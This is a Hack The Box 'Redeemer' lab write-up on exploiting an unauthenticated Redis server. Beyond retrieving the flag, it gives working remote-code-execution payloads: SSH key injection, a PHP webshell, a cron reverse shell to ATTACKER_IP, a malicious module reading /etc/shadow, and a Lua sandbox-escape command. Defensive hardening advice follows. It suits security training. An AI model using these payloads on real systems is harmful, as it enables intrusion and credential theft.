# Redeemer — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.68.123  
**Creator:** HTB  
**Release Date:** 2021  

---

## Summary

Redeemer is a very easy Linux machine from the HTB Starting Point track that introduces **Redis** (Remote Dictionary Server) — an in-memory key-value database. The target runs Redis on its default port (6379) with **no authentication configured**, allowing anyone on the network to connect, read all stored data, and potentially gain remote code execution. The flag is retrieved by simply connecting to the unprotected Redis instance and querying for stored keys.

While the machine itself is straightforward, Redis exploitation is a critical real-world skill. Redis is one of the most popular databases in the world, used by companies like Twitter, GitHub, Snapchat, and StackOverflow for caching, session management, and real-time data processing. When exposed without authentication — which is the **default configuration** — it becomes one of the most dangerous services on a network, capable of being weaponized for SSH key injection, webshell deployment, cron job creation, and data exfiltration.

**Estimated completion time:** 10–15 minutes

---

## Attack Chain

```
Nmap Scan
 └── Port 6379 — Redis 5.0.7 (no authentication)
      └── redis-cli → connect without credentials
           └── INFO server → version, OS, config path
                └── INFO keyspace → db0 has 4 keys
                     └── SELECT 0 → KEYS * → 4 keys found
                          └── GET flag → flag retrieved
```

---

## Background — What is Redis?

### Overview

**Redis** (Remote Dictionary Server) is an open-source, in-memory data structure store created by Salvatore Sanfilippo in 2009. Unlike traditional databases that store data on disk, Redis keeps all data in RAM, making it extremely fast (sub-millisecond latency for most operations).

Redis is used as:

| Use Case | Description | Example |
|----------|-------------|---------|
| **Cache** | Store frequently accessed data in memory | Web page caching, API response caching |
| **Session Store** | Store user session data | PHP/Python/Node.js session management |
| **Message Broker** | Pub/Sub messaging system | Real-time notifications, chat systems |
| **Queue** | Job/task queue | Background processing, email sending |
| **Leaderboard** | Sorted sets for ranking | Gaming leaderboards, trending topics |
| **Rate Limiter** | Track request counts | API rate limiting, DDoS mitigation |

### Redis Data Structures

Redis supports multiple data structures, not just simple key-value strings:

| Type | Description | Example Command |
|------|-------------|----------------|
| **String** | Simple key-value pair | `SET key "value"` / `GET key` |
| **List** | Ordered collection of strings | `LPUSH list "item"` / `LRANGE list 0 -1` |
| **Set** | Unordered collection of unique strings | `SADD set "member"` / `SMEMBERS set` |
| **Hash** | Field-value pairs (like a dictionary) | `HSET hash field "value"` / `HGETALL hash` |
| **Sorted Set** | Set with score-based ordering | `ZADD zset 1 "member"` / `ZRANGE zset 0 -1` |
| **Stream** | Append-only log structure | `XADD stream * field value` |

### Redis Architecture

```
Client (redis-cli, application) ──TCP:6379──→ Redis Server (in-memory)
                                                  │
                                              ┌───┴───┐
                                              │ RAM   │ ← All data lives here
                                              │ db0   │ ← Default 16 databases (0-15)
                                              │ db1   │
                                              │ ...   │
                                              │ db15  │
                                              └───────┘
                                                  │
                                              (optional)
                                              ┌───┴───┐
                                              │ Disk  │ ← RDB snapshots / AOF log
                                              └───────┘
```

### Default Security Configuration

Redis ships with a **dangerously insecure default configuration**:

| Setting | Default | Risk |
|---------|---------|------|
| `bind` | `0.0.0.0` (all interfaces) | Accessible from any network |
| `requirepass` | *(empty)* — no password | Anyone can connect |
| `protected-mode` | `yes` (since Redis 3.2) | Only blocks if bind is default AND no password. Easily bypassed |
| `port` | `6379` | Well-known, easy to find with nmap |
| `rename-command` | *(none)* | Dangerous commands like CONFIG, DEBUG available |

**Protected mode** (added in Redis 3.2) provides minimal protection: it refuses connections from non-loopback interfaces only when both `bind` is unset AND `requirepass` is empty. If either is explicitly configured — even to insecure values — protected mode is inactive.

---

## Enumeration

### Initial Port Scan

```bash
nmap -sC -sV -Pn 10.129.68.123
```

The default nmap scan may not find Redis because it only scans the top 1000 ports. Redis (6379) may require a broader scan:

```bash
# Full port scan
nmap -p- -sV --min-rate 5000 10.129.68.123

# Or scan common database ports explicitly
nmap -sV -p 6379,27017,5432,3306,1433,9200,5984 10.129.68.123
```

Expected output:
```
PORT     STATE SERVICE VERSION
6379/tcp open  redis   Redis key-value store 5.0.7
```

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 6379 | Redis | 5.0.7 | No authentication banner — open access |

### Understanding the Output

- **Redis 5.0.7** — Released in 2019. While not the latest version, it has no critical CVEs that change our exploitation approach. The issue is configuration, not version
- **No authentication** — nmap can determine this because Redis responds to commands without requiring AUTH first

### Service-Specific Nmap Scripts

```bash
# Redis-specific NSE scripts
nmap --script redis-info -p 6379 10.129.68.123
nmap --script redis-brute -p 6379 10.129.68.123
```

The `redis-info` script retrieves server information without authentication (equivalent to the `INFO` command).

---

## Exploitation — Unauthenticated Redis Access

### Connecting to Redis

```bash
redis-cli -h 10.129.68.123
```

The connection succeeds immediately — no password prompt, no AUTH required.

**Alternative connection methods:**
```bash
# Specify port explicitly
redis-cli -h 10.129.68.123 -p 6379

# If password was set, authenticate with
redis-cli -h 10.129.68.123 -a 'password'

# Using netcat (if redis-cli unavailable)
echo "INFO" | nc 10.129.68.123 6379
```

### Server Enumeration

#### INFO Command — Server Details

```bash
10.129.68.123:6379> INFO server
```

Key information revealed:
```
# Server
redis_version:5.0.7
redis_mode:standalone
os:Linux 5.4.0-77-generic x86_64
tcp_port:6379
config_file:/etc/redis/redis.conf
executable:/usr/bin/redis-server
process_id:753
run_id:abc123...
uptime_in_seconds:12345
```

This reveals:
- **Redis version** — useful for CVE research
- **OS** — Linux kernel version
- **Config file path** — `/etc/redis/redis.conf`
- **Process ID** — useful for targeting
- **Run mode** — standalone (not clustered)

#### INFO Keyspace — Database Contents

```bash
10.129.68.123:6379> INFO keyspace
```

Output:
```
# Keyspace
db0:keys=4,expires=0,avg_ttl=0
```

**Analysis:**
- **db0** — Database 0 (default) has 4 keys
- **expires=0** — No keys have expiration set
- **avg_ttl=0** — Average time-to-live is 0 (keys are permanent)
- Databases 1-15 are empty (not shown)

#### CONFIG GET — Server Configuration

```bash
10.129.68.123:6379> CONFIG GET *
```

This dumps ALL server configuration parameters. Key entries to look for:

| Parameter | What to check |
|-----------|--------------|
| `requirepass` | Is a password set? (empty = no password) |
| `dir` | Current working directory (can be changed for exploitation) |
| `dbfilename` | Current database dump filename (can be changed) |
| `bind` | Which interfaces Redis listens on |
| `save` | RDB persistence schedule |
| `logfile` | Log file path |
| `slaveof` | Is this a replica? |

```bash
# Check specific settings
CONFIG GET requirepass        # → "" (empty = no password)
CONFIG GET dir                # → "/var/lib/redis"
CONFIG GET dbfilename         # → "dump.rdb"
CONFIG GET bind               # → "" or "0.0.0.0"
```

### Enumerating Data

#### Select Database

```bash
10.129.68.123:6379> SELECT 0
```

Redis supports 16 databases by default (numbered 0-15). Database 0 is the default. Always check all databases:

```bash
# Check each database
SELECT 0
DBSIZE
SELECT 1
DBSIZE
# ... through SELECT 15
```

#### List All Keys

```bash
10.129.68.123:6379> KEYS *
```

Output:
```
1) "temp"
2) "stor"
3) "numb"
4) "flag"
```

#### Check Key Types and Values

```bash
# Check the data type of each key
TYPE temp        # → string
TYPE stor        # → string
TYPE numb        # → string
TYPE flag        # → string

# Get values of string keys
GET temp
GET stor
GET numb
GET flag          # ← This is the flag!
```

For non-string key types:
```bash
# Hash
HGETALL <key>

# List
LRANGE <key> 0 -1

# Set
SMEMBERS <key>

# Sorted Set
ZRANGE <key> 0 -1 WITHSCORES
```

### Retrieve the Flag

```bash
10.129.68.123:6379> GET flag
```

---

## Advanced Redis Exploitation Techniques

Beyond data theft, an unauthenticated writable Redis instance can be weaponized for **remote code execution** through several techniques:

### Technique 1: SSH Key Injection

If Redis runs as a user with a home directory (e.g., `redis` user has `/var/lib/redis`):

```bash
# Generate SSH key on attacker machine
ssh-keygen -t rsa -f redis_key -N ""

# Prepare the key with padding (Redis adds junk around the value)
(echo -e "\n\n"; cat redis_key.pub; echo -e "\n\n") > payload.txt

# Upload to Redis
cat payload.txt | redis-cli -h 10.129.68.123 -x SET sshkey

# Change Redis dump location to target's SSH directory
redis-cli -h 10.129.68.123 CONFIG SET dir /var/lib/redis/.ssh
redis-cli -h 10.129.68.123 CONFIG SET dbfilename authorized_keys
redis-cli -h 10.129.68.123 SAVE

# Connect via SSH
ssh -i redis_key redis@10.129.68.123
```

**Requirements:** Redis user must have a valid home directory with `.ssh/` or the ability to create it. The `CONFIG SET dir` command must not be disabled.

### Technique 2: Webshell via Redis

If a web server runs on the same machine and Redis can write to the web root:

```bash
redis-cli -h 10.129.68.123
> CONFIG SET dir /var/www/html
> CONFIG SET dbfilename shell.php
> SET webshell "<?php system($_GET['cmd']); ?>"
> SAVE
```

Access the webshell: `http://10.129.68.123/shell.php?cmd=id`

**Requirements:** Redis must have write access to the web root directory. A web server must be running.

### Technique 3: Cron Job Injection

Write a reverse shell cron job:

```bash
redis-cli -h 10.129.68.123
> CONFIG SET dir /var/spool/cron/crontabs
> CONFIG SET dbfilename redis
> SET cron "\n\n* * * * * /bin/bash -i >& /dev/tcp/ATTACKER_IP/9001 0>&1\n\n"
> SAVE
```

**Requirements:** Redis must have write access to the cron directory. The user's cron directory must exist. Works on Debian/Ubuntu (`/var/spool/cron/crontabs/`) and CentOS/RHEL (`/var/spool/cron/`).

### Technique 4: Redis Module Loading (RCE)

Redis supports dynamic module loading. An attacker can compile a malicious module and load it:

```bash
# On attacker machine
git clone https://github.com/n0b0dyCN/RedisModules-ExecuteCommand
cd RedisModules-ExecuteCommand
make

# Transfer module.so to a location Redis can access
# Then load it
redis-cli -h 10.129.68.123 MODULE LOAD /path/to/module.so

# Execute commands
redis-cli -h 10.129.68.123 system.exec "id"
redis-cli -h 10.129.68.123 system.exec "cat /etc/shadow"
```

**Requirements:** Redis 4.0+ (module support), `CONFIG SET dir` not disabled, ability to transfer files to the target.

### Technique 5: Lua Script Execution

Redis supports Lua scripting. While sandboxed, some versions have sandbox escapes:

```bash
redis-cli -h 10.129.68.123 EVAL "return redis.call('INFO')" 0
```

In vulnerable versions, Lua sandbox escapes (like CVE-2022-0543 in Debian-packaged Redis) allow full command execution:

```bash
# CVE-2022-0543 (Debian/Ubuntu Redis with Lua)
redis-cli -h 10.129.68.123 EVAL 'local io_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_io"); local io = io_l(); local f = io.popen("id", "r"); local res = f:read("*a"); f:close(); return res' 0
```

### Technique 6: Replication-Based Attack (Master-Slave)

An attacker can set up a rogue Redis server and make the target replicate from it:

```bash
# On attacker: run redis-rogue-server
python3 redis-rogue-server.py --rhost 10.129.68.123 --lhost ATTACKER_IP

# This tool:
# 1. Makes the target a replica of the attacker's Redis
# 2. Sends a malicious .so module via replication
# 3. Loads the module on the target
# 4. Provides command execution
```

Tool: https://github.com/Dliv3/redis-rogue-server

---

## Redis Enumeration Methodology (Cheat Sheet)

```bash
# 1. Connect
redis-cli -h TARGET

# 2. Server info
INFO server                    # Version, OS, config path
INFO clients                   # Connected clients
INFO memory                    # Memory usage
INFO keyspace                  # Databases with key counts

# 3. Configuration
CONFIG GET requirepass          # Is password set?
CONFIG GET dir                  # Working directory
CONFIG GET dbfilename           # Dump filename
CONFIG GET bind                 # Listening interfaces
CONFIG GET rename-command       # Are commands renamed?

# 4. Enumerate all databases
SELECT 0; DBSIZE; KEYS *
SELECT 1; DBSIZE; KEYS *
# ... through 15

# 5. Dump all data
# For each key:
TYPE <key>
# Then appropriate GET/HGETALL/LRANGE/SMEMBERS

# 6. Check for sensitive data
# Look for: session tokens, API keys, passwords, user data

# 7. Test write access
SET test "can_I_write"
DEL test

# 8. Test CONFIG SET (critical for exploitation)
CONFIG SET dir /tmp
CONFIG SET dir /var/lib/redis    # Reset
```

---

## Flags

| Flag | Location | Method |
|------|----------|--------|
| flag | Redis db0, key "flag" | Unauthenticated access → KEYS * → GET flag |

---

## Tools Used

| Tool | Purpose | Installation |
|------|---------|-------------|
| nmap | Port scanning and service detection | Pre-installed on Kali |
| redis-cli | Redis command-line client | `apt install redis-tools` |
| redis-rogue-server | Replication-based RCE tool | GitHub (Python) |
| RedisModules-ExecuteCommand | Malicious Redis module for RCE | GitHub (C) |

---

## Real-World Redis Security Incidents

| Incident | Year | Impact |
|----------|------|--------|
| **Redis Worm** | 2018 | Automated worm spread by writing SSH keys to exposed Redis instances, compromising thousands of servers for cryptomining |
| **P2PInfect** | 2023 | Peer-to-peer worm targeting Redis with Lua sandbox escape (CVE-2022-0543), spreading across Linux and Windows |
| **Redigo Malware** | 2022 | Malware targeting exposed Redis for cryptomining using replication-based module loading |
| **Shodan Exposure** | Ongoing | At any time, Shodan shows 50,000+ Redis instances exposed to the internet, most without authentication |

---

## Defense Recommendations

### Redis Hardening Checklist

1. **Set a strong password** — `requirepass <64+ character random string>` in `redis.conf`
   ```
   requirepass YourSuperStrongRandomPasswordHere123!@#
   ```

2. **Bind to localhost only** — unless remote access is needed
   ```
   bind 127.0.0.1 ::1
   ```

3. **Enable protected mode** — extra safety when no password is set
   ```
   protected-mode yes
   ```

4. **Use Redis ACLs** (Redis 6.0+) — granular user permissions
   ```
   user default on >password ~* &* +@all
   user readonly on >readpass ~* &* +@read -@admin -@dangerous
   ```

5. **Rename dangerous commands** — prevent exploitation even with access
   ```
   rename-command CONFIG ""
   rename-command DEBUG ""
   rename-command FLUSHALL ""
   rename-command FLUSHDB ""
   rename-command MODULE ""
   rename-command SLAVEOF ""
   rename-command REPLICAOF ""
   ```

6. **Enable TLS** (Redis 6.0+) — encrypt data in transit
   ```
   tls-port 6379
   port 0
   tls-cert-file /path/to/cert.pem
   tls-key-file /path/to/key.pem
   ```

7. **Firewall rules** — restrict Redis to only necessary clients
   ```bash
   iptables -A INPUT -p tcp --dport 6379 -s ALLOWED_IP -j ACCEPT
   iptables -A INPUT -p tcp --dport 6379 -j DROP
   ```

8. **Run as unprivileged user** — never run Redis as root
   ```bash
   # Redis should run as 'redis' user with minimal permissions
   sudo -u redis redis-server /etc/redis/redis.conf
   ```

9. **Disable persistence if not needed** — reduce disk write attack surface
   ```
   save ""
   appendonly no
   ```

10. **Monitor with Sentinel** — detect failures and misconfigurations
    ```
    sentinel monitor mymaster 127.0.0.1 6379 2
    ```

---

## Key Takeaways

1. **Redis Default Configuration is Dangerous** — Redis ships with no password and binds to all interfaces. Even with "protected mode" (since 3.2), it is trivially bypassed. Any Redis instance accessible from the network without `requirepass` is a critical vulnerability that should be reported as HIGH severity

2. **Beyond Data Theft** — Unauthenticated Redis access is not just about reading data. It enables remote code execution through multiple techniques: SSH key injection, webshell deployment, cron job creation, module loading, and replication attacks. A single exposed Redis instance can compromise the entire server

3. **In-Memory Databases are High-Value Targets** — Redis, Memcached, and similar services often contain session tokens, cached credentials, API keys, and other sensitive data that changes rapidly. They are frequently overlooked in security assessments because administrators focus on traditional databases

4. **Port 6379 is a Priority** — When you see this port in an nmap scan, always connect with `redis-cli` without credentials. Run `CONFIG GET requirepass` — if it returns an empty string, the instance is completely open. This takes 10 seconds and can be the highest-impact finding of an assessment

5. **CONFIG SET is the Key** — The `CONFIG SET dir` and `CONFIG SET dbfilename` commands are what transform data access into code execution. If these commands are available (not renamed), and Redis has write permissions to critical directories, the server is fully compromised

6. **Defense: Rename Dangerous Commands** — Even if Redis needs to be accessible, renaming `CONFIG`, `DEBUG`, `MODULE`, `SLAVEOF`, and `FLUSHALL` to empty strings prevents the most dangerous exploitation techniques while maintaining normal application functionality

7. **OSCP Relevance** — Redis appears in OSCP machines and real-world assessments. The enumeration methodology (connect → INFO → KEYS → GET/HGETALL) and the SSH key injection technique are essential knowledge. The CONFIG SET exploitation path is a classic that every pentester should know

---

## References

- Redis Official Documentation: https://redis.io/docs/
- Redis Security Page: https://redis.io/docs/management/security/
- HackTricks — Redis Pentesting: https://book.hacktricks.xyz/network-services-pentesting/6379-pentesting-redis
- Redis RCE via SSH Key: https://packetstormsecurity.com/files/134200/Redis-Remote-Command-Execution.html
- CVE-2022-0543 — Redis Lua Sandbox Escape: https://nvd.nist.gov/vuln/detail/CVE-2022-0543
- redis-rogue-server: https://github.com/Dliv3/redis-rogue-server
- MITRE ATT&CK — T1505.003 Server Software Component: Web Shell: https://attack.mitre.org/techniques/T1505/003/
